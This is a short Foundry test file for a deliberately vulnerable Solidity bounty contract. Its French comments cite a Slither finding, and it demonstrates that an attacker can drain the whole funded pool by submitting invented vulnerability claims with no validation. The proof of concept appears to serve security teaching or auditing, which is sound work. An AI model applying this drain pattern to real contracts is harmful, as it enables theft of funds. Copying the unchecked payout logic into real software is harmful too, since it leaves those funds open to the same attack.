// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {BountyClaim} from "../../src/vulnerable/BountyClaim.sol";

contract ClaimWithoutValidationTest is Test {
    BountyClaim claimC;
    address company = makeAddr("company");
    address attacker = makeAddr("attacker");

    function setUp() public {
        claimC = new BountyClaim();
        vm.deal(company, 10 ether);
        vm.prank(company);
        claimC.fund{value: 5 ether}();
    }

    // Slither (arbitrary-send-eth) : aucune verification que la faille declaree existe
    function test_anyoneDrainsPoolWithInventedFindings() public {
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            claimC.claim(keccak256(abi.encode("faille inventee", i)));
        }
        vm.stopPrank();

        assertEq(attacker.balance, 5 ether);
        assertEq(address(claimC).balance, 0);
    }
}
